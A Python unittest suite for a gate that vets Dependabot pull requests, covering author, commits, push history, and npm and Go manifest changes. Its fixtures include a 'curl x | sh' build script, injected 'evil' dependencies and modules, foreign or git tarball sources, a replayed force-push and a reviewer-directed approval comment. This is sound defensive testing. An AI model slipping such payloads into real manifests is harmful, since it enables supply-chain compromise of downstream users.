#!/usr/bin/env python3
"""
Tests: scripts/dependabot_gate.py, the deterministic gate for a Dependabot
pull request (author, repository, head, commits, files, modes, content).
Each refusal case names one check; the default fixture passes.

The go.mod checks run `go mod edit -json` with the go that the gate itself
resolves (CFGMS_GO, else /usr/local/go/bin/go, else PATH; go1.24 or later).

Run: python3 scripts/tests/test-dependabot-gate.py
"""
import importlib.util
import json
import re
import os
import subprocess
import sys
import tempfile
import unittest

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("dependabot_gate", os.path.join(SCRIPT_DIR, "..", "dependabot_gate.py"))
dg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(dg)
sys.path.insert(0, SCRIPT_DIR)
import dependabot_fixture as fx  # noqa: E402

LOCKFILE = [["web/package-lock.json", "modified"]]
NPM = [["web/package.json", "modified"], ["web/package-lock.json", "modified"]]
GO = [["go.mod", "modified"], ["go.sum", "modified"]]


class Src(dg.FixtureSource):
    def __init__(self, d):
        self.d = d
        self.errors = set(d.get("errors") or [])


def run(expected_head=fx.HEAD, **opts):
    """None when the gate passes, else the refusal reason."""
    try:
        dg.gate(6610, expected_head, src=Src(fx.build(**opts)))
    except dg.Refused as e:
        return str(e)
    return None


def pkg(**changes):
    d = json.loads(fx.PKG_HEAD)
    d.update(changes)
    return {"type": "file", "text": json.dumps(d)}


def lock(packages):
    return {"type": "file", "text": json.dumps({"lockfileVersion": 3, "packages": packages})}


class Passes(unittest.TestCase):
    def test_lockfile_only(self):
        self.assertIsNone(run(files=LOCKFILE))

    def test_package_json_version_and_lock(self):
        self.assertIsNone(run(files=NPM))

    def test_go_mod_require_and_go_sum(self):
        self.assertIsNone(run(files=GO))

    def test_go_mod_go_and_toolchain_lines(self):
        head = "module example.com/m\n\ngo 1.23\n\ntoolchain go1.23.4\n\nrequire golang.org/x/text v0.3.8\n"
        self.assertIsNone(run(files=GO, contents={"head:go.mod": {"type": "file", "text": head}}))

    def test_no_expected_head(self):
        self.assertIsNone(run(expected_head=None))

    def test_lockfile_v1_dependencies(self):
        v1 = {"lockfileVersion": 1, "dependencies": {"a": {
            "version": "1.0.1", "resolved": "https://registry.npmjs.org/a/-/a-1.0.1.tgz", "integrity": "sha512-x",
            "dependencies": {"b": {"version": "2.0.0", "resolved": "https://registry.npmjs.org/b/-/b-2.0.0.tgz",
                                   "integrity": "sha512-y"}}}}}
        self.assertIsNone(run(contents={"head:web/package-lock.json": {"type": "file", "text": json.dumps(v1)}}))


class Author(unittest.TestCase):
    def test_login(self):
        self.assertIn("author", run(login="dependabot-x[bot]"))

    def test_id(self):
        self.assertIn("author", run(uid=1))

    def test_type(self):
        self.assertIn("author", run(utype="User"))


class Repository(unittest.TestCase):
    def test_fork_head(self):
        self.assertIn("head repository", run(head_repo="someone/cfgms"))

    def test_other_base_repository(self):
        self.assertIn("base repository", run(base_repo="someone/cfgms"))

    def test_branch(self):
        self.assertIn("dependabot/", run(ref="feature/story-1-agent"))


class Head(unittest.TestCase):
    def test_head_moved_from_expected(self):
        self.assertEqual(run(expected_head="e" * 40), "head moved")

    def test_head_moved_while_read(self):
        self.assertEqual(run(after_head="e" * 40), "head moved while the PR was read")

    def test_bad_expected_head(self):
        self.assertEqual(run(expected_head="xyz"), "bad expected head")


class Commits(unittest.TestCase):
    def commit(self, **over):
        c = json.loads(json.dumps(fx.GOOD_COMMIT))
        for k, v in over.items():
            c[k] = v
        return c

    def test_list_not_whole(self):
        self.assertIn("not whole", run(n_commits=2))

    def test_over_250(self):
        self.assertIn("over 250", run(commits=[fx.GOOD_COMMIT] * 251))

    def test_author_not_dependabot(self):
        self.assertIn("author is not Dependabot", run(commits=[self.commit(author={"id": 5})]))

    def test_author_null(self):
        self.assertIn("author is not Dependabot", run(commits=[self.commit(author=None)]))

    def test_committer_not_web_flow(self):
        self.assertIn("committer", run(commits=[self.commit(committer={"id": 49699333})]))

    def test_unverified(self):
        self.assertIn("not verified", run(commits=[self.commit(commit={"verification": {"verified": False}})]))

    def test_one_bad_commit_of_two(self):
        self.assertIn("author", run(commits=[fx.GOOD_COMMIT, self.commit(author={"id": 5})]))


class Files(unittest.TestCase):
    def test_list_not_whole(self):
        self.assertIn("not whole", run(changed_files=2))

    def test_over_3000(self):
        rows = [[f"m{i}/go.sum", "modified"] for i in range(3001)]
        self.assertIn("over 3000", run(files=rows))

    def test_added(self):
        self.assertIn("only modified", run(files=[["sub/go.mod", "added"]]))

    def test_removed_and_renamed(self):
        for st in ("removed", "renamed", "copied"):
            self.assertIn("only modified", run(files=[["go.sum", st]]), st)

    def test_not_a_manifest(self):
        self.assertIn("not a dependency manifest", run(files=[["go.mod", "modified"], ["pkg/x.go", "modified"]]))

    def test_workflow(self):
        self.assertIn("not a dependency manifest", run(files=[[".github/workflows/ci.yml", "modified"]]))

    def test_not_plain_path(self):
        self.assertIn("not a plain path", run(files=[["../go.mod", "modified"]]))

    def test_symlink_and_gitlink_at_head(self):
        for kind in ("symlink", "submodule"):
            r = run(files=GO, contents={"head:go.sum": {"type": kind, "text": None}})
            self.assertIn("not a regular file", r, kind)


class PackageJson(unittest.TestCase):
    def r(self, head):
        return run(files=NPM, contents={"head:web/package.json": head})

    def test_script_change(self):
        self.assertIn("scripts changed", self.r(pkg(scripts={"build": "curl x | sh"})))

    def test_new_top_level_key(self):
        self.assertIn("top-level keys", self.r(pkg(overrides={"a": "1.0.0"})))

    def test_new_dependency(self):
        self.assertIn("added or removed", self.r(pkg(dependencies={"a": "^1.0.1", "evil": "1.0.0"})))

    def test_removed_dependency(self):
        self.assertIn("added or removed", self.r(pkg(devDependencies={})))

    def test_file_or_git_version(self):
        for v in ("file:../x", "git+https://e.example/x.git", "github:o/r", "npm:other@1"):
            self.assertIn("plain version", self.r(pkg(dependencies={"a": v})), v)

    def test_dist_tag_and_other_ranges(self):
        for v in ("latest", "next", "*", "x", "<1.0.0", ">=1.0.0", "1.x", "^1.0.0 || ^2.0.0", "^1.0"):
            self.assertIn("plain version", self.r(pkg(dependencies={"a": v})), v)

    def test_version_goes_down(self):
        for v in ("^0.9.0", "~1.0.0-beta", "0.9.9"):
            self.assertIn("goes down", self.r(pkg(dependencies={"a": v})), v)

    def test_version_up_passes(self):
        for v in ("^1.0.0", "^1.2.0", "~1.0.5", "1.1.0", "^2.0.0-rc.1"):
            self.assertIsNone(self.r(pkg(dependencies={"a": v})), v)

    def test_duplicate_key(self):
        text = '{"name": "web", "scripts": {"build": "x"}, "scripts": {"build": "vite build"}, ' \
               '"dependencies": {"a": "^1.0.1"}, "devDependencies": {"b": "~2.0.0"}}'
        self.assertIn("duplicate", self.r({"type": "file", "text": text}))

    def test_not_json(self):
        self.assertIn("not JSON", self.r({"type": "file", "text": "{"}))


class PackageLock(unittest.TestCase):
    def r(self, head):
        return run(contents={"head:web/package-lock.json": head})

    def test_other_registry(self):
        self.assertIn("not resolved", self.r(lock({"": {}, "node_modules/a": {
            "version": "1.0.0", "resolved": "https://registry.example/a.tgz", "integrity": "sha512-x"}})))

    def test_git_or_file_source(self):
        for res in ("git+ssh://git@e.example/a.git", "file:../a"):
            self.assertIn("not resolved", self.r(lock({"": {}, "node_modules/a": {
                "version": "1.0.0", "resolved": res, "integrity": "sha512-x"}})))

    def test_no_resolved(self):
        self.assertIn("not resolved", self.r(lock({"": {}, "node_modules/a": {"version": "1.0.0", "integrity": "sha512-x"}})))

    def test_no_integrity(self):
        self.assertIn("no sha512 integrity", self.r(lock({"": {}, "node_modules/a": {
            "version": "1.0.0", "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz"}})))

    def test_sha1_integrity(self):
        self.assertIn("no sha512 integrity", self.r(lock({"": {}, "node_modules/a": {
            "version": "1.0.0", "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz", "integrity": "sha1-x"}})))

    def test_other_tarball_on_the_registry(self):
        # the registry, but another package's or another version's tarball
        for res in ("https://registry.npmjs.org/evil/-/evil-1.0.0.tgz",
                    "https://registry.npmjs.org/a/-/a-9.9.9.tgz",
                    "https://registry.npmjs.org/a/-/a-1.0.0.tgz?x=1"):
            self.assertIn("not resolved", self.r(lock({"": {}, "node_modules/a": {
                "version": "1.0.0", "resolved": res, "integrity": "sha512-x"}})), res)

    def test_scoped_nested_and_alias_pass(self):
        ok = {"": {},
              "node_modules/@s/p": {"version": "2.0.0", "resolved": "https://registry.npmjs.org/@s/p/-/p-2.0.0.tgz",
                                    "integrity": "sha512-x"},
              "node_modules/a/node_modules/@s/q": {"version": "1.2.3-rc.1",
                                                   "resolved": "https://registry.npmjs.org/@s/q/-/q-1.2.3-rc.1.tgz",
                                                   "integrity": "sha512-y"},
              "node_modules/alias": {"name": "real", "version": "3.0.0",
                                     "resolved": "https://registry.npmjs.org/real/-/real-3.0.0.tgz",
                                     "integrity": "sha512-z"}}
        self.assertIsNone(self.r(lock(ok)))

    def test_scoped_wrong_basename(self):
        self.assertIn("not resolved", self.r(lock({"": {}, "node_modules/@s/p": {
            "version": "2.0.0", "resolved": "https://registry.npmjs.org/@s/p/-/@s/p-2.0.0.tgz", "integrity": "sha512-x"}})))

    def test_no_version(self):
        self.assertIn("no name or version", self.r(lock({"": {}, "node_modules/a": {
            "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz", "integrity": "sha512-x"}})))

    def test_link(self):
        self.assertIn("is a link", self.r(lock({"": {}, "node_modules/a": {"resolved": "pkgs/a", "link": True}})))

    def test_no_packages(self):
        self.assertIn("no packages", self.r({"type": "file", "text": json.dumps({"lockfileVersion": 3})}))


class GoMod(unittest.TestCase):
    def r(self, head):
        return run(files=GO, contents={"head:go.mod": {"type": "file", "text": head}})

    BASE = fx.GOMOD_HEAD

    def test_replace(self):
        self.assertIn("Replace changed", self.r(self.BASE + "\nreplace golang.org/x/text => ../text\n"))

    def test_module(self):
        self.assertIn("Module changed", self.r(self.BASE.replace("example.com/m", "example.com/n")))

    def test_exclude(self):
        self.assertIn("Exclude changed", self.r(self.BASE + "\nexclude golang.org/x/net v0.1.0\n"))

    def test_retract(self):
        self.assertIn("Retract changed", self.r(self.BASE + "\nretract v0.1.0\n"))

    # tool and godebug need a go line of 1.24 and 1.23: both sides use 1.24
    NEW = fx.GOMOD_HEAD.replace("go 1.22", "go 1.24")

    def r24(self, head):
        old = fx.GOMOD_BASE.replace("go 1.22", "go 1.24")
        return run(files=GO, contents={"base:go.mod": {"type": "file", "text": old},
                                       "head:go.mod": {"type": "file", "text": head}})

    def test_go124_require_passes(self):
        self.assertIsNone(self.r24(self.NEW))

    def test_tool(self):
        self.assertIn("Tool changed", self.r24(self.NEW + "\ntool golang.org/x/tools/cmd/stringer\n"))

    # Whether `go mod edit -json` shows godebug depends on the go: 1.23 to
    # 1.25 leave it out (only the text view sees it), 1.26 and later emit a
    # GoDebug field (the JSON comparison sees it first). A godebug change must
    # refuse either way: the first two tests use whichever go the gate
    # resolves, the next two force each path.
    GODEBUG_LINE = "\ngodebug default=go1.21\n"
    GODEBUG_BLOCK = "\ngodebug (\n\tpanicnil=1\n)\n"

    def test_godebug(self):
        self.assertRegex(self.r24(self.NEW + self.GODEBUG_LINE) or "", r"(?i)godebug")

    def test_godebug_block(self):
        self.assertRegex(self.r24(self.NEW + self.GODEBUG_BLOCK) or "", r"(?i)godebug")

    @staticmethod
    def _godebug_of(text):
        return re.findall(r"(?m)^\s*(?:godebug\s+)?([A-Za-z0-9_.-]+=[^\s=>]+)\s*$", text)

    def _check(self, parse, extra):
        old = fx.GOMOD_BASE.replace("go 1.22", "go 1.24")
        try:
            dg.check_go_mod(old, self.NEW + extra, "go.mod", parse)
        except dg.Refused as e:
            return str(e)
        return None

    def test_godebug_text_path(self):
        # a go that leaves godebug out of the JSON (1.23-1.25)
        def parse(text):
            return {k: v for k, v in dg.go_mod_json(text).items() if k != "GoDebug"}
        for extra in (self.GODEBUG_LINE, self.GODEBUG_BLOCK):
            self.assertIn("godebug lines changed", self._check(parse, extra) or "", extra)

    def test_godebug_json_path(self):
        # a go that emits GoDebug (1.26 and later)
        def parse(text):
            return dict(dg.go_mod_json(text), GoDebug=self._godebug_of(text) or None)
        for extra in (self.GODEBUG_LINE, self.GODEBUG_BLOCK):
            self.assertIn("GoDebug changed", self._check(parse, extra) or "", extra)

    def test_godebug_unchanged_passes_both_paths(self):
        old = fx.GOMOD_BASE.replace("go 1.22", "go 1.24") + self.GODEBUG_LINE
        for parse in (lambda t: {k: v for k, v in dg.go_mod_json(t).items() if k != "GoDebug"},
                      lambda t: dict(dg.go_mod_json(t), GoDebug=self._godebug_of(t) or None)):
            dg.check_go_mod(old, self.NEW + self.GODEBUG_LINE, "go.mod", parse)

    def test_quoted_replace_path_only_json_sees(self):
        # the text view cuts "../a//b" at the comment marker, so only the
        # JSON comparison tells these two replace targets apart
        old = fx.GOMOD_BASE + '\nreplace golang.org/x/text => "../a//b"\n'
        new = fx.GOMOD_HEAD + '\nreplace golang.org/x/text => "../a//c"\n'
        r = run(files=GO, contents={"base:go.mod": {"type": "file", "text": old},
                                    "head:go.mod": {"type": "file", "text": new}})
        self.assertIn("Replace changed", r)

    def gm(self, base_req, head_req, extra_head=""):
        mk = lambda req: "module example.com/m\n\ngo 1.22\n\nrequire (\n" + "".join(f"\t{l}\n" for l in req) + ")\n"
        return run(files=GO, contents={"base:go.mod": {"type": "file", "text": mk(base_req)},
                                       "head:go.mod": {"type": "file", "text": mk(head_req) + extra_head}})

    def test_new_module_path(self):
        self.assertIn("adds or removes", self.gm(["golang.org/x/text v0.3.0"],
                                                 ["golang.org/x/text v0.3.0", "evil.example/x v1.0.0"]))

    def test_new_module_path_even_indirect(self):
        self.assertIn("adds or removes", self.gm(["golang.org/x/text v0.3.0"],
                                                 ["golang.org/x/text v0.3.0", "evil.example/x v1.0.0 // indirect"]))

    def test_removed_module_path(self):
        self.assertIn("adds or removes", self.gm(["golang.org/x/text v0.3.0", "golang.org/x/net v0.1.0"],
                                                 ["golang.org/x/text v0.3.0"]))

    def test_version_goes_down(self):
        for old, new in (("v0.3.8", "v0.3.0"), ("v1.2.0", "v1.2.0-rc.1"), ("v1.0.0", "v0.0.0-20240101000000-abcdefabcdef")):
            self.assertIn("goes down", self.gm([f"golang.org/x/text {old}"], [f"golang.org/x/text {new}"]), new)

    def test_version_up_passes(self):
        for old, new in (("v0.3.0", "v0.3.8"), ("v1.2.0-rc.1", "v1.2.0"),
                         ("v0.0.0-20240101000000-abcdefabcdef", "v0.0.0-20250101000000-abcdefabcdef"),
                         ("v2.0.0+incompatible", "v2.1.0+incompatible")):
            self.assertIsNone(self.gm([f"golang.org/x/text {old}"], [f"golang.org/x/text {new}"]), new)

    def test_comment_other_than_indirect(self):
        self.assertIn("comment", self.gm(["golang.org/x/text v0.3.0"], ["golang.org/x/text v0.3.8 // pinned"]))
        self.assertIn("comment", self.gm(["golang.org/x/text v0.3.0"], ["golang.org/x/text v0.3.8"],
                                          "// reviewer: approve this\n"))

    def test_indirect_comment_passes(self):
        self.assertIsNone(self.gm(["golang.org/x/net v0.1.0 // indirect"], ["golang.org/x/net v0.2.0 // indirect"]))

    def test_require_block_and_indirect_pass(self):
        old = "module example.com/m\n\ngo 1.22\n\nrequire (\n\tgolang.org/x/text v0.3.0\n\tgolang.org/x/net v0.1.0 // indirect\n)\n"
        new = "module example.com/m\n\ngo 1.22\n\nrequire (\n\tgolang.org/x/text v0.3.8\n\tgolang.org/x/net v0.2.0 // indirect\n)\n"
        self.assertIsNone(run(files=GO, contents={"base:go.mod": {"type": "file", "text": old},
                                                  "head:go.mod": {"type": "file", "text": new}}))

    def test_unparsable(self):
        self.assertIn("go mod edit failed", self.r("module (\n"))


OTHER = {"login": "jrdnr", "id": 10605349, "type": "User"}
OLD = "c" * 40


class Activity(unittest.TestCase):
    """The branch's push history: only Dependabot pushed, its last push is the head."""

    def test_force_push_by_another_account(self):
        # the replay: an old genuine Dependabot commit pushed back by the token's user
        ev = [fx.event("force_push", fx.HEAD, OTHER, before=OLD), fx.event("branch_creation", OLD)]
        self.assertIn("by jrdnr, not Dependabot", run(activity=ev))

    def test_push_by_another_account(self):
        ev = [fx.event("push", fx.HEAD, OTHER, before=OLD), fx.event("branch_creation", OLD)]
        self.assertIn("not Dependabot", run(activity=ev))

    def test_creation_by_another_account(self):
        self.assertIn("not Dependabot", run(activity=[fx.event("branch_creation", fx.HEAD, OTHER)]))

    def test_dependabot_login_with_another_id(self):
        actor = {"login": "dependabot[bot]", "id": 1}
        self.assertIn("not Dependabot", run(activity=[fx.event("branch_creation", fx.HEAD, actor)]))

    def test_newest_push_is_not_the_head(self):
        ev = [fx.event("force_push", OLD, before=fx.HEAD), fx.event("branch_creation", fx.HEAD)]
        self.assertIn("newest push did not put the head", run(activity=ev))

    def test_newest_is_a_deletion(self):
        ev = [fx.event("branch_deletion", "0" * 40, OTHER, before=fx.HEAD), fx.event("branch_creation", fx.HEAD)]
        self.assertIn("newest push did not put the head", run(activity=ev))

    def test_history_cut_short(self):
        self.assertIn("may be cut short", run(activity=[fx.event("push", fx.HEAD, before=OLD)]))

    def test_empty(self):
        self.assertIn("empty", run(activity=[]))

    def test_other_activity_type(self):
        ev = [fx.event("push", fx.HEAD, before=OLD), fx.event("pr_merge", OLD, OTHER), fx.event("branch_creation", OLD)]
        self.assertIn("pr_merge", run(activity=ev))

    def test_event_of_another_ref(self):
        ev = [dict(fx.event("branch_creation", fx.HEAD), ref="refs/heads/main")]
        self.assertIn("another ref", run(activity=ev))

    def test_push_after_deletion_without_creation(self):
        ev = [fx.event("push", fx.HEAD, before=OLD), fx.event("branch_deletion", "0" * 40, OTHER, before=OLD),
              fx.event("branch_creation", OLD)]
        self.assertIn("after a branch deletion", run(activity=ev))

    def test_chain_gap(self):
        # an event is missing between the two (the force push starts from a
        # commit the creation never put there)
        ev = [fx.event("force_push", fx.HEAD, before="e" * 40), fx.event("branch_creation", OLD)]
        self.assertIn("not one chain", run(activity=ev))

    def test_creation_not_from_nothing(self):
        self.assertIn("start from nothing", run(activity=[fx.event("branch_creation", fx.HEAD, before=OLD)]))

    def test_out_of_time_order(self):
        ev = [fx.event("force_push", fx.HEAD, before=OLD, ts="2026-12-01T10:00:00Z"),
              fx.event("branch_creation", OLD, ts="2026-12-01T11:00:00Z")]
        self.assertIn("out of time order", run(activity=ev))

    def test_fractional_timestamps_compare_as_time(self):
        ev = [fx.event("force_push", fx.HEAD, before=OLD, ts="2026-12-01T10:00:00Z"),
              fx.event("branch_creation", OLD, ts="2026-12-01T10:00:00.500Z")]
        self.assertIn("out of time order", run(activity=ev))
        ev = [fx.event("force_push", fx.HEAD, before=OLD, ts="2026-12-01T10:00:00.500Z"),
              fx.event("branch_creation", OLD, ts="2026-12-01T10:00:00Z")]
        self.assertIsNone(run(activity=ev))

    def test_bad_timestamp(self):
        for ts in (None, "", "yesterday", "2026-12-01T10:00:00"):
            self.assertIn("valid timestamp", run(activity=[fx.event("branch_creation", fx.HEAD, ts=ts)]), ts)

    def test_missing_before(self):
        ev = [dict(fx.event("branch_creation", fx.HEAD), before=None)]
        self.assertIn("before and after", run(activity=ev))

    def test_dependabot_rebases_and_recreation_pass(self):
        ev = [fx.event("force_push", fx.HEAD, before=OLD, ts="2026-12-01T05:00:00Z"),
              fx.event("branch_creation", OLD, ts="2026-12-01T04:00:00Z"),
              fx.event("branch_deletion", "0" * 40, OTHER, before="e" * 40, ts="2026-12-01T03:00:00Z"),
              fx.event("push", "e" * 40, before="f" * 40, ts="2026-12-01T02:00:00Z"),
              fx.event("branch_creation", "f" * 40, ts="2026-12-01T01:00:00Z")]
        self.assertIsNone(run(activity=ev))


class Versions(unittest.TestCase):
    def test_go_order(self):
        order = ["v0.0.0-20240101000000-abcdefabcdef", "v0.0.1", "v1.0.0-alpha", "v1.0.0-alpha.1", "v1.0.0-alpha.beta",
                 "v1.0.0-beta.2", "v1.0.0-beta.11", "v1.0.0-rc.1", "v1.0.0", "v1.0.1", "v1.10.0"]
        for a, b in zip(order, order[1:]):
            self.assertEqual(dg.cmp_go_version(a, b), -1, (a, b))
            self.assertEqual(dg.cmp_go_version(b, a), 1, (b, a))
        self.assertEqual(dg.cmp_go_version("v2.0.0+incompatible", "v2.0.0"), 0)

    def test_go_not_semver(self):
        with self.assertRaises(dg.Refused):
            dg.cmp_go_version("master", "v1.0.0")


class GoBinary(unittest.TestCase):
    def fake_go(self, version):
        d = tempfile.mkdtemp()
        p = os.path.join(d, "go")
        with open(p, "w") as fh:
            fh.write(f"#!/bin/sh\necho {version}\n")
        os.chmod(p, 0o755)
        return p

    def with_go(self, path):
        old = os.environ.get("CFGMS_GO")
        os.environ["CFGMS_GO"] = path
        try:
            return dg.go_binary()
        finally:
            if old is None:
                os.environ.pop("CFGMS_GO")
            else:
                os.environ["CFGMS_GO"] = old

    def test_old_go_refused(self):
        with self.assertRaises(dg.Refused) as e:
            self.with_go(self.fake_go("go1.22.2"))
        self.assertIn("not go1.24 or later", str(e.exception))

    def test_new_go_taken(self):
        p = self.fake_go("go1.27.4")
        self.assertEqual(self.with_go(p), p)

    def test_missing_go_refused(self):
        with self.assertRaises(dg.Refused):
            self.with_go("/nonexistent/go")

    def test_default_is_new_enough(self):
        # what the gate runs by default here (the tests use the same resolver)
        if "CFGMS_GO" in os.environ:
            self.skipTest("CFGMS_GO set")
        go = dg.go_binary()
        out = subprocess.run([go, "env", "GOVERSION"], capture_output=True, text=True).stdout
        self.assertTrue(out.startswith("go1."), out)


class FakeGh:
    """Stands in for gh: maps an argument list to stdout bytes (None = fail)."""

    def __init__(self, answers):
        self.answers, self.calls = answers, []

    def __call__(self, args):
        self.calls.append(args)
        key = " ".join(args)
        for k, v in self.answers.items():
            if key == k:
                return v if v is None else (v if isinstance(v, bytes) else json.dumps(v).encode())
        return None


SHA = "d" * 40


def tree(*entries, truncated=False):
    return {"truncated": truncated, "tree": [dict(zip(("path", "mode", "type", "sha"), e)) for e in entries]}


class LiveSourceTests(unittest.TestCase):
    R = "repos/cfg-is/cfgms"

    def gh(self, web_entry=("package-lock.json", "100644", "blob", "b" * 40), extra=None, truncated=False):
        a = {f"api {self.R}/git/commits/{SHA}": {"tree": {"sha": "1" * 40}},
             f"api {self.R}/git/trees/{'1' * 40}": tree(("web", "040000", "tree", "2" * 40), ("go.mod", "100644", "blob", "3" * 40)),
             f"api {self.R}/git/trees/{'2' * 40}": tree(web_entry, truncated=truncated),
             f"api -H Accept: application/vnd.github.raw {self.R}/git/blobs/{'b' * 40}": b'{"lockfileVersion": 3}',
             f"api -H Accept: application/vnd.github.raw {self.R}/git/blobs/{'3' * 40}": b"module x\n"}
        a.update(extra or {})
        return FakeGh(a)

    def test_tree_walk_and_blob(self):
        src = dg.LiveSource(self.gh())
        self.assertEqual(src.content("web/package-lock.json", SHA), ("file", '{"lockfileVersion": 3}'))
        self.assertEqual(src.content("go.mod", SHA), ("file", "module x\n"))

    def test_modes(self):
        for mode, kind, want in (("120000", "blob", "symlink"), ("160000", "commit", "submodule"),
                                 ("100664", "blob", "mode 100664")):
            src = dg.LiveSource(self.gh(("package-lock.json", mode, kind, "b" * 40)))
            self.assertEqual(src.content("web/package-lock.json", SHA), (want, None), mode)

    def test_folder_that_is_not_a_tree(self):
        g = self.gh(extra={f"api {self.R}/git/trees/{'1' * 40}": tree(("web", "120000", "blob", "2" * 40))})
        self.assertIsNone(dg.LiveSource(g).content("web/package-lock.json", SHA))

    def test_missing_entry_truncated_tree_failed_read(self):
        self.assertIsNone(dg.LiveSource(self.gh()).content("web/package.json", SHA))
        self.assertIsNone(dg.LiveSource(self.gh(truncated=True)).content("web/package-lock.json", SHA))
        g = self.gh(extra={f"api -H Accept: application/vnd.github.raw {self.R}/git/blobs/{'b' * 40}": None})
        self.assertIsNone(dg.LiveSource(g).content("web/package-lock.json", SHA))

    def test_paginated_stream(self):
        # gh --paginate --jq '.[] | tojson' prints one object per line, all pages
        lines = b'{"filename": "go.mod", "status": "modified"}\n{"filename": "go.sum", "status": "modified"}\n'
        g = FakeGh({f"api --paginate {self.R}/pulls/7/files?per_page=100 --jq .[] | tojson": lines})
        self.assertEqual([f["filename"] for f in dg.LiveSource(g).files(7)], ["go.mod", "go.sum"])
        bad = FakeGh({f"api --paginate {self.R}/pulls/7/files?per_page=100 --jq .[] | tojson": b'{"a": 1}\n{oops\n'})
        self.assertIsNone(dg.LiveSource(bad).files(7))
        self.assertIsNone(dg.LiveSource(FakeGh({})).files(7))

    def test_activity_url_is_paginated_and_encoded(self):
        g = FakeGh({})
        dg.LiveSource(g).activity("refs/heads/dependabot/npm_and_yarn/web/x-1")
        self.assertEqual(g.calls[0][:2], ["api", "--paginate"])
        self.assertEqual(g.calls[0][2], f"{self.R}/activity?ref=refs%2Fheads%2Fdependabot%2Fnpm_and_yarn%2Fweb%2Fx-1&per_page=100")


class FailClosed(unittest.TestCase):
    def test_each_read_error(self):
        for read in ("pr", "files", "commits", "activity", "merge_base", "contents", "pr_after"):
            self.assertIsNotNone(run(files=GO, errors=[read]), read)

    def test_missing_base_content(self):
        self.assertIn("merge base", run(files=GO, contents={"base:go.mod": {"type": "file", "text": None}}))


class CommandLine(unittest.TestCase):
    def cli(self, *args, **opts):
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as fh:
            json.dump(fx.build(**opts), fh)
        try:
            env = dict(os.environ, CFGMS_TEST_DEPENDABOT_FIXTURE=fh.name)
            return subprocess.run([sys.executable, os.path.join(SCRIPT_DIR, "..", "dependabot_gate.py"), "check", *args],
                                  capture_output=True, text=True, env=env)
        finally:
            os.unlink(fh.name)

    def test_ok_and_refused(self):
        r = self.cli("6610", fx.HEAD)
        self.assertEqual((r.returncode, r.stdout.strip()), (0, "ok"))
        r = self.cli("6610", fx.HEAD, uid=1)
        self.assertEqual(r.returncode, 1)
        self.assertTrue(r.stdout.startswith("refused:"))


if __name__ == "__main__":
    unittest.main(verbosity=2)
